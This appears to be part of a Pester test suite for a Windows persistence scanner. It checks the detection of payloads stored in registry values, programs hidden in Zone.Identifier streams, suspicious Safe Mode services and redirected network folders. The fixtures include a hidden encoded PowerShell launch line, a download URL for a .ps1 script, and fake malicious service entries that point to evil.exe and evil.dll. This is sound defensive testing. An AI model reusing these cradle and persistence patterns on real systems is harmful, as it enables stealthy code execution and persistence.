            Add-PlTextHits -Item $big -Text ('some words. ' * 90000) | Should -Be 0
            $big.ReasonList -join ' ' | Should -Match 'Only the first .* characters'
        }
        It 'is found in a registry value after <Before> characters of other text: <Want>' -TestCases @(
            @{ Before = 0; Want = $true }, @{ Before = 8100; Want = $true }, @{ Before = 9000; Want = $true }, @{ Before = 200000; Want = $true }, @{ Before = 270000; Want = $false }
        ) {
            param($Before, $Want)
            $r = Test-PlStoredPayload -Data (('lorem ipsum, ' * [int]($Before / 13)) + ' ' + $script:Cradle5)
            ($null -ne $r) | Should -Be $Want
            if ($Want) { $r.Sev | Should -Be 'High' }
        }
        It 'cuts a text into pieces that overlap and leave nothing out' {
            $t = -join (1..9000 | ForEach-Object { [char](65 + ($_ % 26)) })
            $p = @(Get-PlTextPieces -Text $t -Size 4000 -Max 20000)
            $p.Count | Should -Be 3
            $p[0] + $p[1].Substring(1024) + $p[2].Substring(1024) | Should -BeExactly $t
            @(Get-PlTextPieces -Text '').Count | Should -Be 0
            @(Get-PlTextPieces -Text $t -Size 4000 -Max 4000).Count | Should -Be 1
        }
    }

    Context 'A stream with the name of an ordinary one' {
        It 'is judged by what it holds: <Case>' -TestCases @(
            @{ Case = 'the mark of a download'; Name = 'Zone.Identifier'; Length = 120; Head = ''; Want = $true }
            @{ Case = 'a mark with long addresses that name scripts'; Name = 'Zone.Identifier'; Length = 2400; Head = "[ZoneTransfer]`nZoneId=3`nReferrerUrl=https://raw.githubusercontent.com/a/b/powershell%20-enc%20IEX`nHostUrl=https://203.0.113.9/a.ps1"; Want = $true }
            @{ Case = 'the icon of a favourite'; Name = 'favicon'; Length = 15086; Head = ([string][char]0 + [char]1); Want = $true }
            @{ Case = 'an empty marker'; Name = 'encryptable'; Length = 0; Head = ''; Want = $true }
            @{ Case = 'a program'; Name = 'Zone.Identifier'; Length = 40960; Head = 'MZxx'; Want = $false }
            @{ Case = 'a program under another name, in other case'; Name = 'SMARTSCREEN'; Length = 40960; Head = 'MZxx'; Want = $false }
            @{ Case = 'a script behind the mark'; Name = 'Zone.Identifier'; Length = 900; Head = "[ZoneTransfer]`nZoneId=3`npowershell -nop -w hidden -enc AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"; Want = $false }
            @{ Case = 'a name no program writes'; Name = 'data'; Length = 3; Head = ''; Want = $false }
        ) {
            param($Case, $Name, $Length, $Head, $Want)
            $script:StreamHead = $Head
            Mock Get-PlStreamHead { $script:StreamHead }
            Test-PlStreamExpected -Name $Name -Length $Length -Path 'C:\Users\Public\a.txt' | Should -Be $Want
        }
        It 'lists a program in a stream called Zone.Identifier, and not a real mark' -Skip:(-not $script:OnWindows) {
            $tag = 'paltest_zone_' + [guid]::NewGuid().ToString('N').Substring(0, 8)
            $bad = Join-Path ([System.IO.Path]::GetTempPath()) ($tag + '_bad.txt')
            $good = Join-Path ([System.IO.Path]::GetTempPath()) ($tag + '_good.txt')
            try {
                foreach ($f in @($bad, $good)) { Set-Content -LiteralPath $f -Value '' -NoNewline }
                Set-Content -LiteralPath $bad -Stream 'Zone.Identifier' -Value ('MZ' + ('x' * 2000)) -NoNewline -Encoding Ascii
                Set-Content -LiteralPath $good -Stream 'Zone.Identifier' -Value ("[ZoneTransfer]`r`nZoneId=3`r`nHostUrl=https://example.com/" + ('a' * 900)) -NoNewline -Encoding Ascii
                $items = @(Get-PlHideStreams | Where-Object { ([string]$_.Path).Contains($tag) })
                @($items | ForEach-Object { '{0}={1}' -f $_.Path, $_.Severity }) | Should -Be @($bad + '=High')
            }
            finally { Remove-Item -LiteralPath $bad, $good -Force -ErrorAction SilentlyContinue }
        }
    }

    Context 'A service in Safe Mode' {
        BeforeEach {
            $script:Safe = @{}
            Mock Get-PlRegSubKeyNames { @($script:Safe.Keys | Sort-Object) } -ParameterFilter { $Path -like '*\SafeBoot\Minimal' }
            Mock Get-PlRegSubKeyNames { @() } -ParameterFilter { $Path -notlike '*\SafeBoot\Minimal' }
            Mock Get-PlRegValue { $s = ($Path -replace '^.*\\Services\\', '' -replace '\\Parameters$', ''); $n = $Name; if ($Path -like '*\Parameters') { $n = 'P:' + $Name }; if ($script:Safe.ContainsKey($s) -and $script:Safe[$s].ContainsKey($n)) { return $script:Safe[$s][$n] }; return $Default }
            Mock Test-PlOnDisk { $false }
            Mock Get-PlSignatureInfo { New-TestSig 'Unsigned' }
            Mock Get-PlSignatureInfo { New-TestSig 'Windows' } -ParameterFilter { $Path -match '(?i)\\System32\\|\\cmdcopy\.exe$' }
            Mock Get-PlSignatureInfo { New-TestSig 'Microsoft' } -ParameterFilter { $Path -like '*\Microsoft Tool\*' }
        }
        It 'is flagged when <Case>' -TestCases @(
            @{ Case = 'it gives a program of its own the ServiceDll of Windows'; Keys = @{ ImagePath = 'C:\Users\Public\evil.exe'; 'P:ServiceDll' = 'C:\Windows\System32\wuaueng.dll'; Type = 16 }; Path = 'C:\Users\Public\evil.exe' }
            @{ Case = 'cmd.exe runs something for it'; Keys = @{ ImagePath = 'C:\Windows\System32\cmd.exe /c C:\Users\Public\evil.cmd'; Type = 16 }; Path = 'C:\Windows\System32\cmd.exe' }
            @{ Case = 'it is a copy of a program of Windows elsewhere'; Keys = @{ ImagePath = 'D:\Tools\cmdcopy.exe'; Type = 16 }; Path = 'D:\Tools\cmdcopy.exe' }
            @{ Case = 'its DLL is not signed'; Keys = @{ ImagePath = 'C:\Windows\System32\svchost.exe -k netsvcs'; 'P:ServiceDll' = 'C:\ProgramData\e\evil.dll'; Type = 32 }; Path = 'C:\ProgramData\e\evil.dll' }
        ) {
            param($Case, $Keys, $Path)
            $script:Safe = @{ 'EvilSvc' = $Keys }
            $items = @(Get-PlSafeModeServices)
            @($items | ForEach-Object { '{0}|{1}|{2}' -f $_.Name, $_.Path, $_.FindingText }) | Should -Be @('Safe Mode (Minimal): EvilSvc|' + $Path + '|PERS-EARLYBOOT')
            $items[0].SevRank | Should -BeGreaterOrEqual 4
        }
        It 'is flagged when its name ends as that of a driver does, and a driver is left to the drivers' {
            $script:Safe = @{ 'evil.sys' = @{ ImagePath = 'C:\Users\Public\evil.exe'; Type = 16 }; 'MyDrv' = @{ ImagePath = 'system32\drivers\my.sys'; Type = 1 }; 'vga.sys' = @{} }
            @(Get-PlSafeModeServices | ForEach-Object { $_.Name }) | Should -Be @('Safe Mode (Minimal): evil.sys')
        }
        It 'is not listed when it is one of Windows or Microsoft, as every one of a clean Windows is' {
            $script:Safe = @{ 'AppInfo' = @{ ImagePath = 'C:\Windows\System32\svchost.exe -k netsvcs -p'; 'P:ServiceDll' = 'C:\Windows\System32\appinfo.dll'; Type = 32 }
                'vds' = @{ ImagePath = 'C:\Windows\System32\vds.exe'; Type = 16 }; 'Tool' = @{ ImagePath = '"C:\Program Files\Microsoft Tool\t.exe" /svc'; Type = 16 }
                'Base' = @{}; '{4D36E967-E325-11CE-BFC1-08002BE10318}' = @{}; 'msiserver' = @{ ImagePath = 'C:\Windows\System32\msiexec.exe /V'; Type = 16 }
            }
            @(Get-PlSafeModeServices).Count | Should -Be 0
        }
    }

    Context 'A folder on another computer' {
        It 'is not opened, and the checks that read it say so' {
            $script:Pl.TargetUserSid = 'S-1-5-21-1-2-3-1001'
            $script:PlUserFolders = $null
            Mock Get-PlProfilePath { 'C:\Users\bob' }
            Mock Get-PlRegValue { '\\srv\share\Documents' } -ParameterFilter { $Name -eq 'Personal' }
            Mock Get-PlRegValue { '' } -ParameterFilter { $Name -ne 'Personal' }
            Mock Test-Path { throw 'opened' } -ParameterFilter { $LiteralPath -like '\\srv*' }
            Get-PlUserFolder -Name MyDocuments | Should -BeExactly '\\srv\share\Documents'
            Test-PlOnDisk -Path '\\srv\share\Documents' -Container | Should -BeFalse
            Test-PlOnDisk -Path '\\?\UNC\srv\share\a.ps1' | Should -BeFalse
            Should -Invoke Test-Path -Times 0
            Test-PlFolderAway -Path '\\srv\share\Documents' -CheckIds @('PERS-PSPROFILE') | Should -BeTrue
            Test-PlFolderAway -Path 'C:\Users\bob\Documents' -CheckIds @('PERS-SHORTCUTS') | Should -BeFalse
            @($script:Pl.InvNotes['PERS-PSPROFILE']) -join ' ' | Should -Match 'srv\\share\\Documents is on another computer'
            $script:Pl.InvNotes.ContainsKey('PERS-SHORTCUTS') | Should -BeFalse
            $script:PlUserFolders = $null
        }
        It 'finds a file of this PC as before' {
            $f = Join-Path $TestDrive 'here.txt'
            [System.IO.File]::WriteAllText($f, 'x')
            Test-PlOnDisk -Path $f | Should -BeTrue
            Test-PlOnDisk -Path $TestDrive -Container | Should -BeTrue
            Test-PlOnDisk -Path ($f + '.no') | Should -BeFalse
        }
    }
}
